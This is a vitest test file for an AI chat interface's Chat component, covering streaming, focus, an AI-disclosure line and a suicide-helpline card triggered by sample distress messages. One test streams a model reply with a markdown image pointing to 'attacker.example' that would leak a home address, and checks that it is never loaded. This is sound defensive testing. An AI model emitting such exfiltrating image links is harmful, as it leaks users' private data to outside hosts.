import { LocalLlmGenerationError } from '@ci/common';
import { fireEvent, screen, waitFor } from '@testing-library/react';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';

import { renderWithProviders } from '@/test/renderWithProviders';

import { Chat } from './Chat';
import { Channel, FrameEncoder } from './utils';

vi.mock('@/components/ModelSelector', () => ({
  ModelSelector: () => <div data-testid="model-selector" />,
  ToolsOffNotice: () => <div data-testid="tools-off-notice" />,
}));

const uploadState = vi.hoisted(() => ({ loading: false }));

vi.mock('@/api/useUploadFile', () => ({
  useUploadFile: () => [
    { files: [], loading: uploadState.loading, error: null },
    { upload: vi.fn(), reset: vi.fn() },
  ],
}));

/** A chat stream that sends these frames in order, then closes. */
function framedStream(frames: [Channel, string][]): ReadableStream<Uint8Array> {
  const encoder = new FrameEncoder();

  return new ReadableStream<Uint8Array>({
    start(controller) {
      for (const [channel, text] of frames) {
        controller.enqueue(encoder.encodeFrame(channel, text));
      }

      controller.close();
    },
  });
}

describe('Chat', () => {
  it('shows the empty state when there are no messages', () => {
    const { getByText } = renderWithProviders(<Chat emptyState={<div>Start the conversation</div>} />);

    expect(getByText('Start the conversation')).toBeInTheDocument();
  });

  it('renders provided messages and hides the empty state', () => {
    const { getByText, queryByText } = renderWithProviders(
      <Chat
        emptyState={<div>Start the conversation</div>}
        messages={[
          { role: 'user', content: 'hi there' },
          { role: 'assistant', content: 'hello back' },
        ]}
      />,
    );

    expect(getByText('hi there')).toBeInTheDocument();
    expect(getByText('hello back')).toBeInTheDocument();
    expect(queryByText('Start the conversation')).not.toBeInTheDocument();
  });

  it('keeps the mobile transcript inside a rounded, inset scrolling surface', () => {
    const { container } = renderWithProviders(
      <Chat messages={[{ role: 'assistant', content: 'hello back' }]} />,
    );

    expect(container.querySelector('[data-list-scroll]')).toHaveClass(
      'overflow-y-auto',
      'overscroll-contain',
      'rounded-2xl',
      'mx-2',
      'device:rounded-none',
    );
  });

  it('shows the user bubble immediately, even if onSubmit has not resolved', async () => {
    const onSubmit = vi.fn(() => new Promise<boolean>(() => undefined));
    const { getByText, getByRole } = renderWithProviders(<Chat onSubmit={onSubmit} />);

    const textarea = getByRole('textbox');
    fireEvent.change(textarea, { target: { value: 'what is up' } });
    fireEvent.keyDown(textarea, { key: 'Enter' });

    await waitFor(() => expect(getByText('what is up')).toBeInTheDocument());
  });

  /**
   * A refused send leaves its text in the composer (ChatInput only clears on `true`), so the transcript must not
   * also claim it was sent: each refused try added a user bubble with no reply, two tries gave two bubbles.
   */
  describe('a refused send', () => {
    // The composer's own text node would match too — React mirrors a textarea's value into its default value.
    const bubbles = (text: string) => screen.queryAllByText(text, { ignore: 'textarea, script, style' });

    const typeAndSend = (text: string) => {
      const textbox = screen.getByRole('textbox');

      fireEvent.change(textbox, { target: { value: text } });
      fireEvent.keyDown(textbox, { key: 'Enter' });
    };

    it('shows the bubble while the send is still pending', async () => {
      renderWithProviders(<Chat onSubmit={() => new Promise<boolean>(() => undefined)} />);

      typeAndSend('what is up');

      await waitFor(() => expect(bubbles('what is up')).toHaveLength(1));
    });

    it('takes its user bubble back, and the empty state returns with it', async () => {
      const onSubmit = vi.fn().mockResolvedValue(false);

      renderWithProviders(<Chat onSubmit={onSubmit} emptyState={<div>Start the conversation</div>} />);
      typeAndSend('what is up');

      await waitFor(() => expect(onSubmit).toHaveBeenCalledTimes(1));
      await waitFor(() => expect(bubbles('what is up')).toHaveLength(0));
      expect(screen.getByText('Start the conversation')).toBeInTheDocument();
      // Still in the box, so it can be fixed and sent again.
      expect(screen.getByRole('textbox')).toHaveValue('what is up');
    });

    it('leaves no bubble however many times it is tried', async () => {
      const onSubmit = vi.fn().mockResolvedValue(false);

      renderWithProviders(<Chat onSubmit={onSubmit} />);

      typeAndSend('try again');
      await waitFor(() => expect(onSubmit).toHaveBeenCalledTimes(1));
      await waitFor(() => expect(bubbles('try again')).toHaveLength(0));

      typeAndSend('try again!');
      await waitFor(() => expect(onSubmit).toHaveBeenCalledTimes(2));
      await waitFor(() => expect(bubbles('try again!')).toHaveLength(0));
    });

    it('shows exactly one bubble once the retry is accepted', async () => {
      const onSubmit = vi.fn().mockResolvedValueOnce(false).mockResolvedValue(true);

      renderWithProviders(<Chat onSubmit={onSubmit} />);

      typeAndSend('hello');
      await waitFor(() => expect(onSubmit).toHaveBeenCalledTimes(1));
      await waitFor(() => expect(bubbles('hello')).toHaveLength(0));

      typeAndSend('hello!');
      await waitFor(() => expect(onSubmit).toHaveBeenCalledTimes(2));
      await waitFor(() => expect(bubbles('hello!')).toHaveLength(1));
      expect(bubbles('hello')).toHaveLength(0);
    });

    it('keeps the bubble of an accepted send', async () => {
      const onSubmit = vi.fn().mockResolvedValue(true);

      renderWithProviders(<Chat onSubmit={onSubmit} />);
      typeAndSend('what is up');

      await waitFor(() => expect(onSubmit).toHaveBeenCalledTimes(1));
      await new Promise((resolve) => setTimeout(resolve, 20));
      expect(bubbles('what is up')).toHaveLength(1);
    });
  });

  it('never loads a remote image while a reply streams in', async () => {
    // The live reply is painted by the streaming renderer, not by Markdown, so
    // Markdown's own image rule never saw it. The URL arrives split across
    // frames, the way a model's tokens do.
    const src = 'https://attacker.example/log?d=home+address';
    const reply = `Here you go. ![](${src})`;
    const encoder = new FrameEncoder();
    const readable = new ReadableStream<Uint8Array>({
      start(controller) {
        for (const piece of [reply.slice(0, 20), reply.slice(20, 40), reply.slice(40)]) {
          controller.enqueue(encoder.encodeFrame(Channel.TEXT, piece));
        }

        controller.close();
      },
    });

    const { container } = renderWithProviders(
      <Chat messages={[{ role: 'user', content: 'where do I live?' }]} readable={readable} />,
    );

    await waitFor(() => expect(container.querySelector('a[data-remote-image]')).toHaveAttribute('href', src));
    expect(container.querySelector('img')).toBeNull();
  });

  it("skips the server's keep-alive frames, before the reply and between its tokens", async () => {
    // Sent so a proxy that holds the headers until the first body byte lets the reply stream.
    const warn = vi.spyOn(console, 'warn').mockImplementation(() => {});
    const encoder = new FrameEncoder();
    const readable = new ReadableStream<Uint8Array>({
      start(controller) {
        controller.enqueue(encoder.encodeFrame(Channel.KEEPALIVE, ''));
        controller.enqueue(encoder.encodeFrame(Channel.TEXT, 'Hello '));
        controller.enqueue(encoder.encodeFrame(Channel.KEEPALIVE, ''));
        controller.enqueue(encoder.encodeFrame(Channel.TEXT, 'there.\n\n'));
        controller.close();
      },
    });

    const { container } = renderWithProviders(
      <Chat messages={[{ role: 'user', content: 'hi' }]} readable={readable} />,
    );

    await waitFor(() => expect(container.textContent).toContain('Hello there.'));
    expect(warn).not.toHaveBeenCalledWith('Ignored unsupported chunk channel:', expect.anything());
    warn.mockRestore();
  });

  it('shows the last character of a finished reply', async () => {
    // `streaming-markdown` keeps back the last character it was given until the next one arrives or the parser is
    // ended. A reply with no trailing newline lost it on screen until a reload.
    const readable = framedStream([
      [Channel.TEXT, 'Hi '],
      [Channel.TEXT, 'Blake!'],
    ]);

    const { container } = renderWithProviders(
      <Chat messages={[{ role: 'user', content: 'hi' }]} readable={readable} />,
    );

    await waitFor(() => expect(container.textContent).toContain('Hi Blake!'));
  });

  it('shows the last character of a reply block that a tool call ends', async () => {
    const readable = framedStream([
      [Channel.TEXT, 'Let me look that up.'],
      [Channel.TOOL, JSON.stringify([{ function: { name: 'memory.search' } }])],
    ]);

    const { container } = renderWithProviders(
      <Chat messages={[{ role: 'user', content: 'hi' }]} readable={readable} />,
    );

    await waitFor(() => expect(container.textContent).toContain('Let me look that up.'));
  });

  it('shows the last character of the thinking block once the answer starts', async () => {
    const readable = framedStream([
      [Channel.THINK, 'Checking what was requested.'],
      [Channel.TEXT, 'Hi there\n\n'],
    ]);

    const { container } = renderWithProviders(
      <Chat messages={[{ role: 'user', content: 'hi' }]} readable={readable} />,
    );

    await waitFor(() => expect(container.textContent).toContain('Hi there'));
    expect(container.textContent).toContain('Checking what was requested.');
  });

  it('hands over the reply text once when the answer starts after a thinking block', async () => {
    // The first frame after a block change waits a render for its new block and is tried again. It was added to the
    // reply text on every try.
    const readable = framedStream([
      [Channel.THINK, 'Checking.'],
      [Channel.TEXT, 'Hi there'],
    ]);
    const onResponseFinished = vi.fn();

    renderWithProviders(
      <Chat
        messages={[{ role: 'user', content: 'hi' }]}
        readable={readable}
        onResponseFinished={onResponseFinished}
      />,
    );

    await waitFor(() => expect(onResponseFinished).toHaveBeenCalledWith('Hi there'));
  });

  /**
   * A turn whose stream dies — the on-device model failing right after a tool call was the case that motivated this.
   * The notice always says the reply is incomplete; it adds the reason only when the failure carries one.
   */
  describe('a reply whose stream dies', () => {
    const dying = (error: unknown) =>
      new ReadableStream<Uint8Array>({
        start(controller) {
          controller.error(error);
        },
      });

    const renderDying = (error: unknown) => {
      // Chat logs the failure for whoever has the console open; the log is not what is under test.
      vi.spyOn(console, 'error').mockImplementation(() => undefined);

      return renderWithProviders(
        <Chat messages={[{ role: 'user', content: 'search my memory' }]} readable={dying(error)} />,
      );
    };

    it('keeps the generic wording, and adds nothing, for a failure with no reason of its own', async () => {
      renderDying(new Error('socket hang up'));

      expect(await screen.findByText(/The response stream was interrupted/)).toBeInTheDocument();
      expect(screen.queryByText(/Reason:/)).not.toBeInTheDocument();
      // An arbitrary error's text is not the user's business: only a native model failure is explained.
      expect(screen.queryByText(/socket hang up/)).not.toBeInTheDocument();
    });

    it('says why an on-device turn failed, under the generic wording', async () => {
      renderDying(
        new LocalLlmGenerationError(
          'Generation failed: Invalid response from native layer: Input token ids are too long.',
        ),
      );

      expect(await screen.findByText(/The response stream was interrupted/)).toBeInTheDocument();
      expect(
        screen.getByText('Reason: Invalid response from native layer: Input token ids are too long.'),
      ).toBeInTheDocument();
    });

    it('keeps the generic wording alone when the on-device failure had no reason to give', async () => {
      renderDying(new LocalLlmGenerationError('Generation failed'));

      expect(await screen.findByText(/The response stream was interrupted/)).toBeInTheDocument();
      expect(screen.queryByText(/Reason:/)).not.toBeInTheDocument();
    });
  });

  /**
   * The textarea is disabled while a turn loads and streams, which drops focus to <body>. The focus calls made when
   * the stream finished ran while it was still disabled. After a reply the box had no focus, so the next message
   * needed a click first.
   */
  describe('focus after a reply', () => {
    const nextFrame = () => new Promise((resolve) => requestAnimationFrame(() => resolve(undefined)));
    const reply = [
      { role: 'user', content: 'hi there' },
      { role: 'assistant', content: 'hello back' },
    ];

    it('gives the box focus back once the reply has finished and the box is enabled again', async () => {
      const { rerender } = renderWithProviders(<Chat autoFocus loading />);
      const textbox = screen.getByRole('textbox');
      await nextFrame();

      // The finished reply lands while `streaming` is still set, so the box is still disabled when the mount and
      // `messages` focus calls run. They do nothing.
      rerender(<Chat autoFocus streaming messages={reply} />);
      expect(textbox).toBeDisabled();
      await nextFrame();
      expect(textbox).not.toHaveFocus();

      rerender(<Chat autoFocus messages={reply} />);

      await waitFor(() => expect(textbox).toHaveFocus());
    });

    it('gives it back again after a later disable, such as a thread refetch', async () => {
      const { rerender } = renderWithProviders(<Chat autoFocus messages={reply} />);
      const textbox = screen.getByRole('textbox');
      await waitFor(() => expect(textbox).toHaveFocus());

      // What a browser does when the control is disabled (jsdom cannot blur a disabled control, so blur first).
      textbox.blur();
      rerender(<Chat autoFocus disabled messages={reply} />);
      expect(textbox).not.toHaveFocus();
      rerender(<Chat autoFocus messages={reply} />);

      await waitFor(() => expect(textbox).toHaveFocus());
    });

    it('leaves focus where the person moved it while the reply streamed', async () => {
      const { rerender } = renderWithProviders(
        <>
          <button type="button">Elsewhere</button>
          <Chat autoFocus streaming />
        </>,
      );
      const elsewhere = screen.getByRole('button', { name: 'Elsewhere' });
      // Let the mount-time focus attempt run first; it is not what is under test.
      await nextFrame();
      elsewhere.focus();

      rerender(
        <>
          <button type="button">Elsewhere</button>
          <Chat autoFocus />
        </>,
      );

      await nextFrame();
      expect(elsewhere).toHaveFocus();
    });

    it('gives it back after a file upload, which disables the box too', async () => {
      const { rerender } = renderWithProviders(<Chat autoFocus messages={reply} />);
      const textbox = screen.getByRole('textbox');
      await waitFor(() => expect(textbox).toHaveFocus());

      textbox.blur();

      try {
        uploadState.loading = true;
        rerender(<Chat autoFocus messages={reply} />);
        expect(textbox).toBeDisabled();
      } finally {
        uploadState.loading = false;
      }

      rerender(<Chat autoFocus messages={reply} />);

      await waitFor(() => expect(textbox).toHaveFocus());
    });

    it('leaves the box alone on a touch screen, where focus opens the keyboard over the reply', async () => {
      const matchMedia = window.matchMedia;
      // Set on the list itself: a spread copy would lose the methods, which live on its prototype.
      window.matchMedia = (query: string) =>
        Object.defineProperty(matchMedia(query), 'matches', {
          value: query === '(hover: none) and (pointer: coarse)',
        });

      try {
        const { rerender } = renderWithProviders(<Chat autoFocus loading />);
        const textbox = screen.getByRole('textbox');
        await nextFrame();

        rerender(<Chat autoFocus streaming messages={reply} />);
        await nextFrame();
        rerender(<Chat autoFocus messages={reply} />);

        await nextFrame();
        await nextFrame();
        expect(textbox).toBeEnabled();
        expect(textbox).not.toHaveFocus();

        // A thread that updates while the person reads (a dispatch does, on every step) hands Chat new messages.
        rerender(<Chat autoFocus messages={[...reply, { role: 'assistant', content: 'one more step' }]} />);
        await nextFrame();
        await nextFrame();
        expect(textbox).not.toHaveFocus();
      } finally {
        window.matchMedia = matchMedia;
      }
    });

    it('does nothing without autoFocus', async () => {
      const { rerender } = renderWithProviders(<Chat streaming />);
      const textbox = screen.getByRole('textbox');

      rerender(<Chat />);

      await nextFrame();
      expect(textbox).not.toHaveFocus();
    });
  });

  describe('the line that says this is an AI', () => {
    const LINE = 'You are talking to an AI, not a person. It can be wrong.';
    const conversation = Array.from({ length: 40 }, (_, i) => ({
      role: i % 2 === 0 ? 'user' : 'assistant',
      content: `message ${i}`,
    }));

    it.each([
      ['an empty chat', { emptyState: <div>Start the conversation</div> }],
      ['a long conversation', { messages: conversation }],
      ['a chat that is waiting for its answer', { messages: conversation, loading: true }],
      ['a chat that cannot be used', { disabled: true }],
    ])('is there once in %s, outside the part that scrolls', (_, props) => {
      const { container } = renderWithProviders(<Chat {...props} />);
      // Fails when there is more than one, such as one for each message.
      const line = screen.getByText(LINE);

      expect(container.querySelector('[data-list-scroll]')?.contains(line) ?? false).toBe(false);
      // Above the conversation and the message box, so it covers neither the box nor a phone's keyboard bar.
      expect(line.compareDocumentPosition(screen.getByRole('textbox'))).toBe(
        Node.DOCUMENT_POSITION_FOLLOWING,
      );
    });

    it('is plain text that a screen reader does not repeat with each message', () => {
      renderWithProviders(<Chat messages={conversation} />);

      expect(
        screen.getByText(LINE).closest('[aria-live], [role="alert"], [role="status"], [role="log"]'),
      ).toBeNull();
      expect(screen.getByRole('textbox')).not.toHaveAccessibleDescription(LINE);
    });
  });

  describe('help for a person who may hurt themselves', () => {
    const TITLE = 'If you are thinking about suicide or hurting yourself, you can talk to someone now.';
    const card = () => screen.queryByRole('heading', { name: TITLE });
    const bubble = (text: string) => screen.getByText(text, { ignore: 'textarea, script, style' });
    const comesAfter = (first: Element, second: Element) =>
      Boolean(first.compareDocumentPosition(second) & Node.DOCUMENT_POSITION_FOLLOWING);

    const typeAndSend = (text: string) => {
      const textbox = screen.getByRole('textbox');

      fireEvent.change(textbox, { target: { value: text } });
      fireEvent.keyDown(textbox, { key: 'Enter' });
    };

    afterEach(() => {
      vi.unstubAllGlobals();
      vi.restoreAllMocks();
    });

    it('is there as soon as the message is sent, before any answer, and the message still goes out', async () => {
      const onSubmit = vi.fn(() => new Promise<boolean>(() => undefined));

      renderWithProviders(<Chat onSubmit={onSubmit} />);
      expect(card()).not.toBeInTheDocument();

      typeAndSend('I want to kill myself');

      await waitFor(() => expect(card()).toBeInTheDocument());
      expect(comesAfter(bubble('I want to kill myself'), card()!)).toBe(true);
      // Read out at once: the person has just pressed send, and nothing else tells a screen reader.
      expect(screen.getByRole('alert')).toContainElement(card());
      expect(onSubmit).toHaveBeenCalledTimes(1);
      expect(onSubmit).toHaveBeenCalledWith(
        expect.objectContaining({ message: 'I want to kill myself' }),
        expect.anything(),
      );
    });

    it('says who to call, text and look for, with links that do it', async () => {
      renderWithProviders(<Chat onSubmit={() => Promise.resolve(true)} />);
      typeAndSend('quiero morir');

      await waitFor(() => expect(card()).toBeInTheDocument());
      expect(
        screen.getByText(
          'In the US and Canada, call or text 988, any time, free. If someone is in danger right now, call 911. ' +
            'Anywhere else, find a helpline at findahelpline.com.',
        ),
      ).toBeInTheDocument();
      expect(screen.getByRole('link', { name: 'Call 988' })).toHaveAttribute('href', 'tel:988');
      expect(screen.getByRole('link', { name: 'Text 988' })).toHaveAttribute('href', 'sms:988');

      const site = screen.getByRole('link', { name: 'findahelpline.com' });
      expect(site).toHaveAttribute('href', 'https://findahelpline.com');
      // A window of its own: the conversation stays where it is, and the site does not learn where the person came from.
      expect(site).toHaveAttribute('target', '_blank');
      expect(site.getAttribute('rel')).toContain('noreferrer');
    });

    it('stays between the message and the answer, whatever the answer says', async () => {
      const { rerender } = renderWithProviders(<Chat onSubmit={() => Promise.resolve(true)} />);

      typeAndSend('I want to end my life');
      await waitFor(() => expect(card()).toBeInTheDocument());

      rerender(
        <Chat
          onSubmit={() => Promise.resolve(true)}
          readable={framedStream([[Channel.TEXT, 'Here is a recipe for soup.']])}
        />,
      );

      await waitFor(() => expect(bubble('Here is a recipe for soup.')).toBeInTheDocument());
      expect(card()).toBeInTheDocument();
      expect(comesAfter(card()!, bubble('Here is a recipe for soup.'))).toBe(true);
    });

    it.each([
      ['refused', () => Promise.resolve(false)],
      ['broken off by an error', () => Promise.reject(new Error('no connection'))],
    ])('stays when the send is %s, and is there once however often it is tried', async (_, onSubmit) => {
      renderWithProviders(<Chat onSubmit={onSubmit} emptyState={<div>Start the conversation</div>} />);

      typeAndSend('I want to die');
      await screen.findByText(/Message was not sent/);
      expect(screen.getAllByRole('heading', { name: TITLE })).toHaveLength(1);

      typeAndSend('I want to die!');
      await screen.findByText(/Message was not sent/);
      expect(screen.getAllByRole('heading', { name: TITLE })).toHaveLength(1);

      // The next message is about something else, so the card of the one that never went out is done.
      typeAndSend('what is up');
      await waitFor(() => expect(card()).not.toBeInTheDocument());
    });

    it('is under its message in a chat that is opened again, without being read out', () => {
      renderWithProviders(
        <Chat
          messages={[
            { role: 'user', content: 'I cut myself again last night' },
            { role: 'assistant', content: 'Thank you for telling me.' },
          ]}
        />,
      );

      expect(comesAfter(bubble('I cut myself again last night'), card()!)).toBe(true);
      expect(comesAfter(card()!, bubble('Thank you for telling me.'))).toBe(true);
      expect(screen.queryByRole('alert')).not.toBeInTheDocument();
    });

    it('is not there for everyday phrases, nor for what the assistant says', async () => {
      const onSubmit = vi.fn(() => Promise.resolve(true));

      renderWithProviders(
        <Chat
          onSubmit={onSubmit}
          messages={[
            { role: 'user', content: 'how do I kill the process on port 3000' },
            { role: 'assistant', content: 'You wrote "I want to kill myself" in your diary in 2012.' },
          ]}
        />,
      );
      typeAndSend('this traffic is killing me');

      await waitFor(() => expect(onSubmit).toHaveBeenCalledTimes(1));
      expect(bubble('this traffic is killing me')).toBeInTheDocument();
      expect(card()).not.toBeInTheDocument();
    });

    it('leaves out the call and text buttons in the desktop app, which cannot open them', () => {
      vi.stubGlobal('__TAURI_INTERNALS__', {});
      renderWithProviders(<Chat messages={[{ role: 'user', content: 'I want to kill myself' }]} />);

      expect(card()).toBeInTheDocument();
      expect(screen.getByText(/call or text 988/)).toBeInTheDocument();
      expect(screen.getAllByRole('link').map((link) => link.getAttribute('href'))).toEqual([
        'https://findahelpline.com',
      ]);
    });

    describe('in a conversation longer than the screen', () => {
      const scrollTo = vi.fn();

      // jsdom has no layout. Here the conversation is 3000 px long in a view of 500 px, and the card starts at 900 px.
      beforeEach(() => {
        scrollTo.mockClear();
        vi.spyOn(Element.prototype, 'scrollHeight', 'get').mockReturnValue(3000);
        vi.spyOn(Element.prototype, 'clientHeight', 'get').mockReturnValue(500);
        vi.spyOn(Element.prototype, 'getBoundingClientRect').mockImplementation(function (this: Element) {
          return new DOMRect(0, this.getAttribute('role') === 'alert' ? 900 : 0, 300, 200);
        });
        Element.prototype.scrollTo = scrollTo as unknown as typeof Element.prototype.scrollTo;
      });

      it('is not pushed out of view by a long answer', async () => {
        renderWithProviders(<Chat onSubmit={() => new Promise<boolean>(() => undefined)} />);

        typeAndSend('hello');
        await waitFor(() => expect(scrollTo).toHaveBeenLastCalledWith({ top: 2500, behavior: 'smooth' }));

        typeAndSend('I want to kill myself');
        await waitFor(() => expect(scrollTo).toHaveBeenLastCalledWith({ top: 892, behavior: 'smooth' }));
      });

      // The first message of a new chat brings up the whole conversation at once, which then jumps to its end.
      it('is not jumped past when it comes with the first message', async () => {
        renderWithProviders(<Chat onSubmit={() => new Promise<boolean>(() => undefined)} />);

        typeAndSend('I want to kill myself');

        await waitFor(() => expect(scrollTo).toHaveBeenCalledWith({ top: 892, behavior: 'instant' }));
        await waitFor(() => expect(scrollTo).toHaveBeenLastCalledWith({ top: 892, behavior: 'smooth' }));
        expect(
          scrollTo.mock.calls.map(([to]) => (to as ScrollToOptions).top).filter((top) => top !== 892),
        ).toEqual([]);
      });

      it('leaves a conversation without it to open at its end', async () => {
        renderWithProviders(<Chat messages={[{ role: 'user', content: 'What did I plan for Friday?' }]} />);

        await waitFor(() => expect(scrollTo).toHaveBeenCalledWith({ top: 2500, behavior: 'instant' }));
      });
    });
  });

  it('submits a typed message through ChatInput', async () => {
    const onSubmit = vi.fn().mockReturnValue(true);
    const { getByRole } = renderWithProviders(<Chat onSubmit={onSubmit} />);

    const textarea = getByRole('textbox');
    fireEvent.change(textarea, { target: { value: 'what is up' } });
    fireEvent.keyDown(textarea, { key: 'Enter' });

    await waitFor(() =>
      expect(onSubmit).toHaveBeenCalledWith(
        expect.objectContaining({ message: 'what is up' }),
        expect.anything(),
      ),
    );
  });
});
